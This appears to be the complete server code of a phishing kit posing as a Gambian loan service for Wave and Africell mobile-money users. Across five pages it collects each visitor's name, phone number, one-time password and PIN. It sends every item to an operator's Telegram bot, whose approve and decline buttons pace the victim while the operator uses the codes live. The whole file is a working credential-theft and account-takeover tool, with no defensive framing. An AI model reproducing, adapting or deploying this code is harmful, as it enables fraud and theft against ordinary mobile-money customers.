const express = require("express");
const fs = require("fs");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;
const STATE_FILE = path.join(__dirname, "state.json");
const PUBLIC_DIR = path.join(__dirname, "public");
const PUBLIC_INDEX = path.join(PUBLIC_DIR, "index.html");
const ROOT_INDEX = path.join(__dirname, "index.html");

function resolveIndexFile() {
  if (fs.existsSync(PUBLIC_INDEX)) return PUBLIC_INDEX;
  if (fs.existsSync(ROOT_INDEX)) return ROOT_INDEX;
  return null;
}

app.use(express.json());
if (fs.existsSync(PUBLIC_DIR)) {
  app.use(express.static(PUBLIC_DIR));
}

let inquiries = [];
let nextId = 1;
let steps = {};
let telegramOffset = 0;
let polling = false;

function loadState() {
  try {
    if (!fs.existsSync(STATE_FILE)) return;
    const raw = fs.readFileSync(STATE_FILE, "utf8");
    const data = JSON.parse(raw);
    if (Array.isArray(data.inquiries)) inquiries = data.inquiries;
    if (typeof data.nextId === "number" && data.nextId >= 1) nextId = data.nextId;
    if (data.steps && typeof data.steps === "object") steps = data.steps;
    if (typeof data.telegramOffset === "number") telegramOffset = data.telegramOffset;
  } catch (e) {
    console.log("Failed to load state.json, starting fresh:", e.message);
  }
}

function saveState() {
  try {
    const tmp = STATE_FILE + ".tmp";
    const payload = JSON.stringify({ inquiries, nextId, steps, telegramOffset }, null, 2);
    fs.writeFileSync(tmp, payload, "utf8");
    fs.renameSync(tmp, STATE_FILE);
  } catch (e) {
    console.log("Failed to save state.json:", e.message);
  }
}

loadState();

function isValidPhone(p) {
  const d = String(p).replace(/\D/g, "");
  return d.length >= 7 && d.length <= 15;
}

function escapeHTML(value) {
  return String(value).replace(/[&<>"']/g, (char) => ({
    "&": "&amp;",
    "<": "&lt;",
    ">": "&gt;",
    '"': "&quot;",
    "'": "&#39;"
  }[char]));
}

function shortSession(s) {
  return String(s || "").replace("sess_", "").slice(0, 8).toUpperCase();
}

const DIVIDER = "━━━━━━━━━━━━━━━━━━━━";

function formatTelegramCard({ title, sessionId, fields = [], note = "" }) {
  const lines = [
    `<b>${escapeHTML(title)}</b>`,
    DIVIDER,
    `Session: <code>${escapeHTML(shortSession(sessionId))}</code>`
  ];

  for (const [label, value, mono = false] of fields) {
    if (value === undefined || value === null || value === "") continue;
    const safe = escapeHTML(value);
    lines.push(`${escapeHTML(label)}: ${mono ? `<code>${safe}</code>` : safe}`);
  }

  if (note) {
    lines.push(DIVIDER);
    lines.push(note);
  }

  return lines.join("\n");
}

async function sendTelegram(text, replyMarkup) {
  const token = process.env.BOT_TOKEN;
  const chatId = process.env.CHAT_ID;
  if (!token || !chatId) {
    console.log("Telegram not configured - skipping");
    return null;
  }
  try {
    const body = {
      chat_id: chatId,
      text,
      parse_mode: "HTML",
      disable_web_page_preview: true
    };
    if (replyMarkup) body.reply_markup = replyMarkup;
    const response = await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(body)
    });
    const result = await response.json();
    if (!result.ok) {
      console.log("Telegram failed:", result.description || "unknown error");
      return null;
    }
    return result.result ? result.result.message_id : null;
  } catch (e) {
    console.log("Telegram error, continuing:", e.message);
    return null;
  }
}

function approveButtons(sessionId, step) {
  return {
    inline_keyboard: [[
      { text: "✅ APPROVE", callback_data: `step_approve:${sessionId}:${step}` },
      { text: "❌ DECLINE", callback_data: `step_decline:${sessionId}:${step}` }
    ]]
  };
}

async function pollTelegram() {
  if (polling) return;
  const token = process.env.BOT_TOKEN;
  if (!token) return;
  polling = true;
  try {
    const res = await fetch(
      `https://api.telegram.org/bot${token}/getUpdates?timeout=5&offset=${telegramOffset}`
    );
    const data = await res.json();
    if (!data.ok || !Array.isArray(data.result)) return;

    let dirty = false;
    for (const update of data.result) {
      telegramOffset = update.update_id + 1;
      dirty = true;
      if (!update.callback_query) continue;

      const cq = update.callback_query;
      const parts = String(cq.data || "").split(":");
      if (parts[0] === "step_approve" || parts[0] === "step_decline") {
        const sessionId = parts[1];
        const step = parts[2];
        const status = parts[0] === "step_approve" ? "approved" : "declined";
        steps[`${sessionId}_${step}`] = status;

        const item = inquiries.find((i) => i.sessionId === sessionId);
        if (item) {
          if (step === "phone") item.status = status === "approved" ? "phone-approved" : "phone-declined";
          if (step === "otp") item.status = status === "approved" ? "otp-approved" : "otp-declined";
          if (step === "pin") item.status = status === "approved" ? "approved" : "declined";
        }

        try {
          await fetch(`https://api.telegram.org/bot${token}/answerCallbackQuery`, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ callback_query_id: cq.id, text: `Step ${status}` })
          });
        } catch (e) {}

        const badge = status === "approved" ? "🟢 APPROVED" : "🔴 DECLINED";
        await sendTelegram(
          formatTelegramCard({
            title: "⚙️ Action Log",
            sessionId,
            fields: [
              ["Step", step.toUpperCase(), true],
              ["Decision", badge]
            ]
          })
        );
      }
    }
    if (dirty) saveState();
  } catch (e) {
    console.log("Poll error:", e.message);
  } finally {
    polling = false;
  }
}
setInterval(pollTelegram, 2000);

app.get("/healthz", (req, res) => {
  res.status(200).json({ ok: true });
});

app.get("/api/step-status", (req, res) => {
  const key = `${req.query.sessionId}_${req.query.step}`;
  res.json({ status: steps[key] || "pending" });
});

app.post("/api/step", async (req, res) => {
  try {
    const { sessionId, step, language, amount, duration, type, name } = req.body || {};
    let text = "";

    if (step === "language") {
      text = formatTelegramCard({
        title: "🌐 Page 1: Language Selected",
        sessionId,
        fields: [["Language", (language || "en").toUpperCase(), true]]
      });
    } else if (step === "loan") {
      text = formatTelegramCard({
        title: "💰 Page 2: Loan Details",
        sessionId,
        fields: [
          ["Loan Type", type],
          ["Amount", `GMD ${amount}`, true],
          ["Term", `${duration} months`]
        ]
      });
    } else if (step === "name") {
      text = formatTelegramCard({
        title: "👤 Page 3: Applicant Name",
        sessionId,
        fields: [["Full Name", name]]
      });
    }

    if (!text) return res.status(400).json({ message: "Unknown step" });
    await sendTelegram(text);
    res.json({ message: "Info sent" });
  } catch (e) {
    res.status(500).json({ message: e.message });
  }
});

app.post("/api/inquiry", async (req, res) => {
  try {
    const { sessionId, name, phone, amount, network, consent } = req.body || {};
    if (!sessionId || !name || !phone || !amount || !network || consent !== "yes") {
      return res.status(400).json({ message: "Please complete all fields." });
    }
    if (!["Wave", "Africell"].includes(network)) {
      return res.status(400).json({ message: "Choose Wave or Africell" });
    }
    if (!isValidPhone(phone)) {
      return res.status(400).json({ message: "Enter valid phone" });
    }

    const item = {
      id: nextId++,
      sessionId,
      name,
      phone,
      amount,
      network,
      consent,
      status: "pending-phone",
      otp: null,
      pin: null,
      otpExpires: null
    };
    inquiries.push(item);
    steps[`${sessionId}_phone`] = "pending";
    delete steps[`${sessionId}_otp`];
    delete steps[`${sessionId}_pin`];
    saveState();

    await sendTelegram(
      formatTelegramCard({
        title: "📱 Page 3: Phone Verification",
        sessionId,
        fields: [
          ["Inquiry ID", `#${item.id}`, true],
          ["Network", network],
          ["Phone", phone, true],
          ["Amount", `GMD ${amount}`, true]
        ],
        note: "🟡 Approve phone to unlock the OTP page."
      }),
      approveButtons(sessionId, "phone")
    );
    res.json({ message: "Phone sent for approval", id: item.id });
  } catch (e) {
    res.status(500).json({ message: e.message });
  }
});

app.post("/api/verify-otp", async (req, res) => {
  try {
    const { sessionId, id, otp } = req.body || {};
    const item = inquiries.find((i) => i.id === Number(id));
    if (!item) return res.status(404).json({ message: "Not found" });
    const activeSession = item.sessionId || sessionId;
    if (steps[`${activeSession}_phone`] !== "approved") {
      return res.status(403).json({ message: "Phone is not approved yet." });
    }
    if (item.otpExpires && Date.now() > item.otpExpires) {
      return res.status(400).json({ message: "OTP expired after 1:59. Tap Resend." });
    }
    item.otp = String(otp);
    item.status = "validating-otp";
    steps[`${activeSession}_otp`] = "pending";
    saveState();

    await sendTelegram(
      formatTelegramCard({
        title: "🔢 Page 4: OTP Validation",
        sessionId: activeSession,
        fields: [
          ["Inquiry ID", `#${item.id}`, true],
          ["Network", item.network],
          ["Phone", item.phone, true],
          ["OTP Code", otp, true]
        ],
        note: "🟡 Approve OTP to move the user to the PIN page."
      }),
      approveButtons(activeSession, "otp")
    );
    res.json({ message: "OTP sent to Admin for validation" });
  } catch (e) {
    res.status(500).json({ message: e.message });
  }
});

app.post("/api/resend-otp", async (req, res) => {
  try {
    const id = req.body?.id;
    const item = inquiries.find((i) => i.id === Number(id));
    if (!item) return res.status(404).json({ message: "Not found" });
    item.status = "pending-otp";
    item.otpExpires = Date.now() + 119000;
    steps[`${item.sessionId}_otp`] = "pending";
    saveState();

    await sendTelegram(
      formatTelegramCard({
        title: "🔁 Page 4: OTP Resend Requested",
        sessionId: item.sessionId,
        fields: [
          ["Inquiry ID", `#${item.id}`, true],
          ["Network", item.network],
          ["Phone", item.phone, true]
        ],
        note: "🟢 Fresh 1:59 timer started."
      })
    );
    res.json({ message: "Ask Admin for new OTP" });
  } catch (e) {
    res.status(500).json({ message: e.message });
  }
});

app.post("/api/set-pin", async (req, res) => {
  try {
    const { sessionId, id, pin } = req.body || {};
    const item = inquiries.find((i) => i.id === Number(id));
    if (!item) return res.status(404).json({ message: "Not found - please start again" });
    if (!/^[0-9]{4}$/.test(String(pin))) return res.status(400).json({ message: "PIN must be 4 digits" });
    const activeSession = item.sessionId || sessionId;
    item.pin = String(pin);
    item.status = "validating-pin";
    steps[`${activeSession}_pin`] = "pending";
    saveState();

    await sendTelegram(
      formatTelegramCard({
        title: "🔒 Page 5: Final PIN Validation",
        sessionId: activeSession,
        fields: [
          ["Inquiry ID", `#${item.id}`, true],
          ["Network", item.network],
          ["Phone", item.phone, true],
          ["PIN", pin, true]
        ],
        note: "🟡 Approve final PIN to complete the inquiry."
      }),
      approveButtons(activeSession, "pin")
    );
    res.json({ message: "PIN sent for approval" });
  } catch (e) {
    res.status(500).json({ message: e.message });
  }
});

app.get("/api/admin/inquiries", (req, res) => {
  res.json(inquiries);
});

app.post("/api/admin/inquiries/:id/:action", async (req, res) => {
  try {
    const item = inquiries.find((i) => i.id === Number(req.params.id));
    if (!item) return res.status(404).json({ message: "Not found" });
    const approved = req.params.action === "approve";
    item.status = approved ? "approved" : "declined";
    if (item.sessionId) {
      steps[`${item.sessionId}_phone`] = approved ? "approved" : "declined";
      steps[`${item.sessionId}_otp`] = approved ? "approved" : "declined";
      steps[`${item.sessionId}_pin`] = approved ? "approved" : "declined";
    }
    saveState();

    await sendTelegram(
      formatTelegramCard({
        title: `Loan ${item.status.toUpperCase()}`,
        sessionId: item.sessionId,
        fields: [
          ["Inquiry ID", `#${item.id}`, true],
          ["Source", "Admin Dashboard"]
        ]
      })
    );
    res.json(item);
  } catch (e) {
    res.status(500).json({ message: e.message });
  }
});

app.get("*", (req, res) => {
  const indexFile = resolveIndexFile();
  if (!indexFile) {
    return res
      .status(500)
      .send("index.html not found in public/index.html or ./index.html");
  }
  res.sendFile(indexFile);
});

app.listen(PORT, "0.0.0.0", () => {
  console.log(`Server running on port ${PORT}`);
});
